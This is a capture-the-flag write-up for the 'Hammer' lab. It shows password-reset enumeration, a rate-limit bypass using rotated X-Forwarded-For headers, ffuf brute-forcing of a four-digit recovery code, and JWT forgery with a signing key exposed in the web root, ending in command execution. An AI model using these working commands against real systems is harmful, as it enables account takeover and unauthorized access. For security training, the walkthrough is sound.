## Scenario

> With the Hammer in hand, can you bypass the authentication mechanisms and get RCE on the system?

Access via: `10.112.144.2`

## Reconnaissance

### Port Scanning

I started with a full TCP port scan to see what was open.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.112.144.2 -p- -T4
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 20:36 +0200
Stats: 0:00:14 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 58.96% done; ETC: 20:36 (0:00:09 remaining)
Nmap scan report for 10.112.144.2
Host is up (0.034s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
1337/tcp open  waste

Nmap done: 1 IP address (1 host up) scanned in 18.01 seconds
```

Ports 22 and 1337 came back open. I followed up with a version and default-script scan on just those two.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.112.144.2 -p22,1337 -sV -sC
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 20:37 +0200
Nmap scan report for 10.112.144.2
Host is up (0.035s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 4b:04:75:eb:1e:7a:49:98:5c:fc:5f:68:fd:94:7c:56 (RSA)
|   256 e3:9f:a9:d1:15:18:58:5f:0d:65:4f:19:66:cd:4a:60 (ECDSA)
|_  256 c3:d8:73:70:73:c7:32:89:32:22:61:a5:28:28:8d:c5 (ED25519)
1337/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.70 seconds
```

### Web Enumeration

Port 1337 served a login page.

![The login page served on port 1337.](./img/hammer-login-page.png)

There was no `robots.txt`. Wappalyzer identified the stack behind it.

![Wappalyzer showing Apache 2.4.41, PHP and Ubuntu.](./img/hammer-wappalyzer-stack.png)

Checked cookies, and a `PHPSESSID` cookie was already being set despite not having logged in. I tried running its value through CyberChef and hashid to identify it, but neither returned anything useful, so I moved on for the time being.

Checking the page source turned up a developer comment giving away a directory naming convention.

![Login page source with a developer comment stating directories must be named hmr_DIRECTORY_NAME.](./img/hammer-login-source-dev-note.png)

With that in mind, I fuzzed for subdirectories under the `hmr_` prefix.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ ffuf -u 'http://10.112.144.2:1337/hmr_FUZZ' -w /usr/share/wordlists/dirb/common.txt -ic -c

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.112.144.2:1337/hmr_FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

css                     [Status: 301, Size: 321, Words: 20, Lines: 10, Duration: 33ms]
images                  [Status: 301, Size: 324, Words: 20, Lines: 10, Duration: 34ms]
js                      [Status: 301, Size: 320, Words: 20, Lines: 10, Duration: 33ms]
logs                    [Status: 301, Size: 322, Words: 20, Lines: 10, Duration: 34ms]
:: Progress: [4614/4614] :: Job [1/1] :: 1190 req/sec :: Duration: [0:00:06] :: Errors: 0 ::
```

`logs` looked the most promising. I also kicked off the same fuzz with a larger wordlist, and while it was still running it had already turned up the same four directories and nothing else. 

I went to `http://10.112.144.2:1337/hmr_logs/`—directory listing was enabled, and within the directory sat an `error.log` file. Viewed it. 

![The exposed error.log in hmr_logs listing failed authentication for tester@hammer.thm.](./img/hammer-error-log.png)

That gave me a potential username, `tester@hammer.thm`.

## Testing the Login and Password Reset Form

Back on the login page, I tried `admin:admin` as a baseline, which returned a generic failure message.

![Login form returning a generic 'Invalid Email or Password!' message.](./img/hammer-login-generic-error.png)

On the password reset page, submitting `test@test.com` showed an "Invalid email address!" message, which suggested the page could be used as an email-existence check.

![Password reset page returning 'Invalid email address!' for an unknown address.](./img/hammer-reset-invalid-email.png)

I tried the harvested address instead.

![The harvested tester@hammer.thm address entered in the password reset form.](./img/hammer-reset-tester-email.png)

That took me to a recovery code prompt, confirming the address was valid.

![Recovery code prompt with a 180-second countdown and a four-digit code field.](./img/hammer-recovery-code-prompt.png)

I checked the page's source for anything interesting: there was a function for the countdown timer, but nothing beyond that. I cancelled and went back to the login page, then tried the correct email with a wrong password. It gave the same generic "Invalid Email or Password!" message as before, so the login form itself leaked no information about which field was wrong.

## Brute-Forcing the Password (Dead End)

I tried brute-forcing the password for the known email.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hydra -l 'tester@hammer.thm' -P /usr/share/wordlists/rockyou.txt 10.112.144.2 http-post-form '/index.php:email=^USER^&password=^PASS^:F=Invalid Email or Password!' -s 1337 -I -f
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-01 21:08:59
[WARNING] Restorefile (ignored ...) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking http-post-form://10.112.144.2:1337/index.php:email=^USER^&password=^PASS^:F=Invalid Email or Password!
[STATUS] 2764.00 tries/min, 2764 tries in 00:01h, 14341635 to do in 86:29h, 16 active
^CThe session file ./hydra.restore was written. Type "hydra -R" to resume session.
```

I let it run for a little bit, but it was having no success. Given this was a CTF, it suggested that this wasn't the intended route, so I stopped and looked elsewhere.

## Bypassing the Recovery-Code Rate Limit

Looking back at my findings, it struck me as a little odd that a session cookie was assigned before any login attempt, so I opened Burp, turned on the intercept, and sent a test login to see whether there was something interesting going on—nothing of note came from that. 

I continued, going to the password reset page and triggering a recovery code for the tester email again, with Burp capturing the traffic—this _did_ return something: the response carried a `Rate-Limit-Pending` header. This pointed at brute-forcing the 4 digit recovery code, but the rate-limit will have to be bypassed first. 

![Burp capture of the recovery code request with a Rate-Limit-Pending header in the response.](./img/hammer-burp-rate-limit-header.png)

I forwarded the request, typed a random four-digit code, and sent the capture to Repeater to test the default behaviour. Each send reduced the `Rate-Limit-Pending` count by one, and after enough sends it hit zero and the response body changed to "Rate limit exceeded. Please try again later."

![Burp Repeater response showing 'Rate limit exceeded' after Rate-Limit-Pending reached zero.](./img/hammer-burp-rate-limit-exceeded.png)

I tried removing the `Cookie` header entirely to see whether the limit was tied to the session. Resending without it returned `Rate-Limit-Pending: 9` and a redirect saying the time had elapsed—dropping the cookie seems to put the request into a different, unrelated session, which I confirmed by repeating the removal against a fresh session and getting the same "time elapsed" response even though no time had passed. This means that the cookie has to stay the same as the one the countdown belongs to.

![Recovery code request with the Cookie header removed.](./img/hammer-burp-request-no-cookie.png)

![302 response redirecting with 'Time elapsed' and issuing a new session cookie.](./img/hammer-burp-time-elapsed-redirect.png)

I recaptured a fresh request to try something else, and in the meantime read [a blog post cataloguing known rate-limit bypass techniques](https://medium.com/@raxomara/bypassing-rate-limits-all-known-techniques-25891bb5ca59). Adding an `X-Forwarded-For` header looked worth trying.

![Request with an X-Forwarded-For header where the pending count stays at 9.](./img/hammer-burp-xff-bypass.png)

Sending the same request again with a different `X-Forwarded-For` value each time kept the pending count from dropping, confirming that varying the header was enough to dodge the limit.
I turned off the intercept and cancelled the reset in the browser, since I now had a way to brute-force the code directly.

## Brute-Forcing the Recovery Code

I generated every possible four-digit code.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ seq -w 0000 9999 >> 4digitcode.txt

┌──(—REDACTED—㉿kali)-[~]
└─$ tail 4digitcode.txt
9990
9991
9992
9993
9994
9995
9996
9997
9998
9999
```

**Breakdown (first command):**

- `-w` pads every generated number to the same width as the widest value, so each one comes out as four digits

I grabbed a fresh session cookie for this.

![Cookie-Editor showing the PHPSESSID value used for the brute force.](./img/hammer-session-cookie.png)

Built the brute-force command.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ ffuf -u 'http://10.112.144.2:1337/reset_password.php' -X POST -d "recovery_code=FUZZ&s=176" -H "Content-Type: application/x-www-form-urlencoded" -H "Cookie: PHPSESSID=kre7bi43nao44jibv5ji1jii4o" -H "X-Forwarded-For: FUZZ" -w 4digitcode.txt -fr 'Invalid' -c
```

Then triggered the reset-password flow again to get a live countdown, and ran the brute-force command.

![Recovery code prompt with a live countdown before running ffuf.](./img/hammer-recovery-code-countdown.png)

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ ffuf -u 'http://10.112.144.2:1337/reset_password.php' -X POST -d "recovery_code=FUZZ&s=176" -H "Content-Type: application/x-www-form-urlencoded" -H "Cookie: PHPSESSID=kre7bi43nao44jibv5ji1jii4o" -H "X-Forwarded-For: FUZZ" -w 4digitcode.txt -fr 'Invalid' -c

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : POST
 :: URL              : http://10.112.144.2:1337/reset_password.php
 :: Wordlist         : FUZZ: /home/—REDACTED—/4digitcode.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Header           : Cookie: PHPSESSID=kre7bi43nao44jibv5ji1jii4o
 :: Header           : X-Forwarded-For: FUZZ
 :: Data             : recovery_code=FUZZ&s=176
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Regexp: Invalid
________________________________________________

2460                    [Status: 200, Size: 2191, Words: 595, Lines: 53, Duration: 155ms]
```

The code was `2460`. Entering it took me to a reset-password form.

![Reset password form shown after the correct recovery code.](./img/hammer-reset-password-form.png)

I set the password to `tester` and logged in.

![Login form filled with tester@hammer.thm and the new password.](./img/hammer-login-tester.png)

The flag welcomed me on the dashboard.

![Dashboard welcome banner with the role user and a command input.](./img/hammer-dashboard-flag.png)

### Question — What is the flag value after logging in to the dashboard?

**Answer:** `—REDACTED—`

## Escalating to Remote Code Execution

I got logged out shortly after, and at first assumed I'd done it myself. I logged back in, and got logged out again while just sitting on the dashboard, so something else was driving it.

Checking the cookies turned up a new parameter, `persistentSession`, set to `no`.

![Cookie-Editor showing persistentSession set to no.](./img/hammer-cookie-persistent-session-no.png)

I changed it to `yes` and logged in again.

![Cookie-Editor with persistentSession changed to yes.](./img/hammer-cookie-persistent-session-yes.png)

Logging in added a third cookie, `token`, holding a JWT.

![Cookie-Editor showing the new token cookie holding a JWT.](./img/hammer-cookie-jwt-token.png)

Despite having changed the value to yes, I still got logged out again after a while. Checking the source explained why.

![Dashboard source with a script that polls for persistentSession every second and redirects to logout.php.](./img/hammer-dashboard-logout-script.png)

So the client-side check just looks for `persistentSession` to be truthy, polling every second; it isn't a value the server can be told to keep at `True` from the start. I tried capturing the server's response with Burp and rewriting `persistentSession` to `True` in it before the browser saw it, to see if that would stick, but that didn't stick either—the logout kept firing regardless. 

It didn't matter either way, since I could just drive the dashboard's own request directly through Burp Repeater.

### Forging an Admin JWT

Sending `ls` as the command through Repeater worked and listed the web root.

![Burp Repeater sending ls to execute_command.php and listing the web root including a .key file.](./img/hammer-burp-ls-command.png)

Trying to `cat` the key file directly came back disallowed, and so did `bash`, `which`, `whoami`, and `id`—only a limited set of commands seemed to be permitted. The page's source showed the handler behind the command box, including a hardcoded JWT sent with every request.

![Dashboard source showing the AJAX handler that sends commands with a hardcoded JWT.](./img/hammer-dashboard-command-handler.png)

Decoding that JWT showed the current session's claims and header.

![Decoded JWT showing a kid header pointing to a key path and the role user.](./img/hammer-jwt-decoded.png)

The role was `user`, and the header's `kid` pointed at a key file path. The earlier `ls` output had shown a key file sitting in the web root, so I fetched it directly.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ curl -s "http://10.112.144.2:1337/188ade1.key"
—REDACTED—
```

That gave me the signing secret. I built a new token pointing `kid` at the server's actual key path, with the role changed to `admin`, and signed it with the retrieved secret.

![Forged JWT with kid set to the web root key file and the role changed to admin.](./img/hammer-jwt-forged-admin.png)

I replaced both the `Authorization` header and the `token` cookie in Repeater with the forged JWT and sent `whoami`. It worked.

![Burp Repeater running whoami with the forged JWT and returning www-data.](./img/hammer-burp-whoami-admin.png)

With command execution confirmed under the forged token, I searched the filesystem for the flag.

![Burp Repeater running find to locate flag.txt at /home/ubuntu/flag.txt.](./img/hammer-burp-find-flag.png)

It was in `/home/ubuntu/`. I read it and got the flag. 

![Burp Repeater running cat on /home/ubuntu/flag.txt.](./img/hammer-burp-cat-flag.png)

### Question — What is the content of the file /home/ubuntu/flag.txt?

**Answer:** `—REDACTED—`